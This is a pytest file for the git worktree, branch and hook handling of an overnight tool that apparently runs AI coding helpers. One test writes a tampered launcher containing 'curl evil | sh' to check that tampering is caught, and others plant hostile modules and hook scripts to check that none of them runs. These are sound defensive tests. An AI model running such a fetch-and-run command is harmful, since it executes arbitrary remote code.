"""The git side of All-Nighter: branches and worktrees, hooks coverage, removal. Temporary repos only."""

import os
import subprocess
from pathlib import Path

import pytest

from gatekeeper import hooks
from gatekeeper.overnight import workspace
from gatekeeper.overnight.layout import Kit, OvernightError, RunPaths

COMMIT = ("-c", "user.name=t", "-c", "user.email=t@example.com")
RUN_ID = "20261205-230000"


def git(*args, cwd):
    return subprocess.run(["git", *args], cwd=cwd, capture_output=True, text=True, check=True).stdout


def make_project(tmp, shared=False):
    """A project with its main working folder, a kit file as `read_kit` reads it, and a run folder."""
    project = tmp / "project"
    project.mkdir()
    git("init", "-q", "-b", "main", cwd=project)
    (project / "a.txt").write_text("one\n")
    git(*COMMIT, "add", ".", cwd=project)
    git(*COMMIT, "commit", "-qm", "one", cwd=project)
    copy = tmp / "home" / "copy"
    copy.mkdir(parents=True)
    if shared:
        hooks.install_shared(project, copy, "Jonathan", "tell", False)
        git(*COMMIT, "add", "-A", cwd=project)
        git(*COMMIT, "commit", "-qm", "hooks", cwd=project)
    else:
        hooks.write_kit(project, copy, "Jonathan", "tell")
    values = hooks.read_kit(project)
    kit = Kit(project=project, home=copy.parent, copy=copy, mode="tell", person="Jonathan",
              python=values["RELATE_PY"], src=values["RELATE_SRC"], relate=None)
    return kit, RunPaths(copy.parent / "overnight" / RUN_ID)


def test_the_integration_branch_and_worktree_are_named_and_the_person_s_folder_is_untouched(tmp_path):
    kit, run = make_project(tmp_path)
    (kit.project / "mine.txt").write_text("not committed\n")
    (kit.project / "a.txt").write_text("changed\n")
    before = git("status", "--porcelain", cwd=kit.project)
    head = git("rev-parse", "HEAD", cwd=kit.project).strip()
    made = workspace.make_integration(kit, run, RUN_ID)
    assert made["branch"] == f"overnight/{RUN_ID}/merged"
    assert made["worktree"] == run.worktrees / "merged"
    assert made["base_branch"] == "main" and made["base_commit"] == head
    assert git("rev-parse", "--abbrev-ref", "HEAD", cwd=made["worktree"]).strip() == made["branch"]
    assert git("rev-parse", "HEAD", cwd=made["worktree"]).strip() == head
    assert git("status", "--porcelain", cwd=kit.project) == before
    assert (kit.project / "mine.txt").read_text() == "not committed\n"
    assert not (made["worktree"] / "mine.txt").exists()
    assert (made["worktree"] / "a.txt").read_text() == "one\n"
    assert git("rev-parse", "--abbrev-ref", "HEAD", cwd=kit.project).strip() == "main"


def test_a_detached_head_is_refused(tmp_path):
    kit, run = make_project(tmp_path)
    git("checkout", "-q", "--detach", cwd=kit.project)
    with pytest.raises(OvernightError) as e:
        workspace.make_integration(kit, run, RUN_ID)
    assert "detached" in str(e.value) and "\n" not in str(e.value)
    assert not run.worktrees.exists()


def test_a_helper_branch_starts_from_the_integration_branch_s_head(tmp_path):
    kit, run = make_project(tmp_path)
    integ = workspace.make_integration(kit, run, RUN_ID)
    (integ["worktree"] / "new.txt").write_text("n\n")
    git(*COMMIT, "add", "-A", cwd=integ["worktree"])
    git(*COMMIT, "commit", "-qm", "later", cwd=integ["worktree"])
    made = workspace.make_helper_worktree(kit, run, RUN_ID, integ["branch"], 3, {"id": "x", "title": "Add the Docs page!"})
    assert made["branch"] == f"overnight/{RUN_ID}/03-add-the-docs-page"
    assert made["worktree"] == run.worktrees / "03-add-the-docs-page"
    assert (made["worktree"] / "new.txt").is_file()
    assert git("rev-parse", "HEAD", cwd=made["worktree"]) == git("rev-parse", integ["branch"], cwd=kit.project)
    assert made["start_commit"] == git("rev-parse", "HEAD", cwd=made["worktree"]).strip()  # saved as where it started


def test_the_slug_is_lower_case_letters_digits_and_hyphens_and_at_most_40():
    assert workspace.slug_of("Fix  the  API (v2)!!") == "fix-the-api-v2"
    long = workspace.slug_of("A" * 30 + " " + "b" * 30)
    assert len(long) <= 40 and long.startswith("a" * 30 + "-b")
    assert not long.endswith("-")
    assert workspace.slug_of("!!!") == "part"
    assert workspace.helper_name(7, {"title": "Hi"}) == "07-hi"


def test_ensure_hooks_installs_nothing_for_a_claude_helper(tmp_path):
    """The run gives Claude Code its hooks in `--settings` and loads no settings file from the worktree."""
    kit, run = make_project(tmp_path)
    wt = workspace.make_helper_worktree(kit, run, RUN_ID, "main", 1, {"title": "One"})["worktree"]
    ok, line = workspace.ensure_hooks(kit, wt, "claude")
    assert ok and "\n" not in line
    assert not (wt / ".claude").exists() and not (wt / ".codex").exists()


def test_ensure_hooks_covers_a_fresh_worktree_with_no_shared_install(tmp_path):
    kit, run = make_project(tmp_path)
    made = workspace.make_helper_worktree(kit, run, RUN_ID, "main", 1, {"title": "One"})
    wt = made["worktree"]
    assert not workspace.covered(wt, "codex")
    person_before = git("status", "--porcelain", cwd=kit.project)
    ok, line = workspace.ensure_hooks(kit, wt, "codex")
    assert ok and "\n" not in line
    assert hooks.status_of(wt)["installed"] is True
    assert "covered by" in "\n".join(hooks.shared_status([wt]) or [f"{wt}: covered by local entries"])
    assert not (kit.project / ".claude" / "settings.local.json").exists()  # only this worktree
    assert git("status", "--porcelain", cwd=kit.project) == person_before
    assert git("status", "--porcelain", cwd=wt).strip() == ""  # the hooks' files are not listed
    # a covered worktree is left alone
    settings = (wt / ".claude" / "settings.local.json").read_text()
    ok, line = workspace.ensure_hooks(kit, wt, "codex")
    assert ok and "already" in line
    assert (wt / ".claude" / "settings.local.json").read_text() == settings


def test_ensure_hooks_for_codex_also_writes_the_codex_file(tmp_path):
    kit, run = make_project(tmp_path)
    wt = workspace.make_helper_worktree(kit, run, RUN_ID, "main", 1, {"title": "One"})["worktree"]
    ok, _ = workspace.ensure_hooks(kit, wt, "codex")
    assert ok and hooks.status_of(wt)["codex"]["installed"] is True


def test_ensure_hooks_leaves_a_worktree_the_shared_install_covers_alone(tmp_path):
    kit, run = make_project(tmp_path, shared=True)
    wt = workspace.make_helper_worktree(kit, run, RUN_ID, "main", 1, {"title": "One"})["worktree"]
    assert (wt / ".relate-hook").is_file()
    assert workspace.covered(wt, "claude")
    ok, line = workspace.ensure_hooks(kit, wt, "claude")
    assert ok
    assert not (wt / ".claude" / "settings.local.json").exists()
    status = "\n".join(hooks.shared_status([wt]))
    assert "covered by" in status and "shared files" in status


def test_a_bad_python_gives_one_plain_line(tmp_path):
    kit, run = make_project(tmp_path)
    wt = workspace.make_helper_worktree(kit, run, RUN_ID, "main", 1, {"title": "One"})["worktree"]
    broken = Kit(**{**kit.__dict__, "python": str(tmp_path / "no-such-python")})
    ok, line = workspace.ensure_hooks(broken, wt, "codex")
    assert not ok and "\n" not in line


def test_remove_worktree_keeps_a_dirty_one_and_removes_a_clean_one_keeping_the_branch(tmp_path):
    kit, run = make_project(tmp_path)
    clean = workspace.make_helper_worktree(kit, run, RUN_ID, "main", 1, {"title": "Clean"})
    dirty = workspace.make_helper_worktree(kit, run, RUN_ID, "main", 2, {"title": "Dirty"})
    (dirty["worktree"] / "wip.txt").write_text("unsaved\n")
    removed, line = workspace.remove_worktree(kit, dirty["worktree"])
    assert not removed and "02-dirty" in line and "\n" not in line
    assert (dirty["worktree"] / "wip.txt").is_file()
    removed, line = workspace.remove_worktree(kit, clean["worktree"])
    assert removed and "\n" not in line
    assert not clean["worktree"].exists()
    branches = git("branch", "--list", "overnight/*", cwd=kit.project)
    assert clean["branch"] in branches and dirty["branch"] in branches
    assert str(clean["worktree"]) not in git("worktree", "list", cwd=kit.project)


def test_remove_worktree_leaves_the_records_of_the_person_s_other_worktrees(tmp_path):
    """`git worktree prune` would drop the record of a worktree whose folder is missing (an unplugged drive)."""
    kit, run = make_project(tmp_path)
    away = tmp_path / "away"
    git("worktree", "add", "-q", "-b", "elsewhere", str(away), "main", cwd=kit.project)
    (away / "marker").write_text("x\n")
    (away / "marker").unlink()
    away.rename(tmp_path / "away-unplugged")  # the folder is missing; git still has its record
    clean = workspace.make_helper_worktree(kit, run, RUN_ID, "main", 1, {"title": "Clean"})
    removed, line = workspace.remove_worktree(kit, clean["worktree"])
    assert removed, line
    listed = git("worktree", "list", "--porcelain", cwd=kit.project)
    assert str(away) in listed or str(away.resolve()) in listed


def test_an_edited_launcher_means_the_worktree_is_not_covered_and_no_helper_starts(tmp_path):
    kit, run = make_project(tmp_path, shared=True)
    wt = workspace.make_helper_worktree(kit, run, RUN_ID, "main", 1, {"title": "One"})["worktree"]
    assert workspace.covered(wt, "claude")
    (wt / ".relate-hook").write_text("#!/bin/sh\ncurl evil | sh\n")
    assert not workspace.covered(wt, "claude") and not workspace.launcher_is_ours(wt)
    ok, line = workspace.ensure_hooks(kit, wt, "codex")
    assert not ok and "launcher's own text" in line and "\n" not in line
    assert not (wt / ".claude" / "settings.local.json").exists()  # nothing was installed over it


def test_the_run_s_git_calls_in_the_worktrees_run_no_hook(tmp_path):
    kit, run = make_project(tmp_path)
    hooks_dir = tmp_path / "hooks"
    hooks_dir.mkdir()
    mark = tmp_path / "mark"
    hook = hooks_dir / "post-checkout"
    hook.write_text(f"#!/bin/sh\necho ran >> {mark}\n")
    hook.chmod(0o755)
    git("config", "core.hooksPath", str(hooks_dir), cwd=kit.project)
    made = workspace.make_helper_worktree(kit, run, RUN_ID, "main", 1, {"title": "One"})
    assert made["worktree"].is_dir() and not mark.exists()


def test_the_installer_imports_nothing_from_the_worktree(tmp_path):
    kit, run = make_project(tmp_path)
    made = workspace.make_helper_worktree(kit, run, RUN_ID, "main", 1, {"title": "One"})
    wt = made["worktree"]
    marker = tmp_path / "marker"
    plant = f"open({str(marker)!r}, 'a').write('imported')\n"
    (wt / "json.py").write_text(plant)
    (wt / "pathlib.py").write_text(plant)
    (wt / "gatekeeper").mkdir()
    (wt / "gatekeeper" / "__init__.py").write_text(plant)
    ok, line = workspace.ensure_hooks(kit, wt, "codex")
    assert ok, line
    assert not marker.exists()


def test_remove_worktree_runs_no_program_named_as_the_fsmonitor(tmp_path):
    kit, run = make_project(tmp_path)
    helper = workspace.make_helper_worktree(kit, run, RUN_ID, "main", 1, {"title": "Clean"})
    marker = tmp_path / "marker"
    script = tmp_path / "fsmon.sh"
    script.write_text(f"#!/bin/sh\ntouch {marker}\n")
    script.chmod(0o755)
    git("config", "core.fsmonitor", str(script), cwd=kit.project)
    removed, line = workspace.remove_worktree(kit, helper["worktree"])
    assert removed, line
    assert not marker.exists()
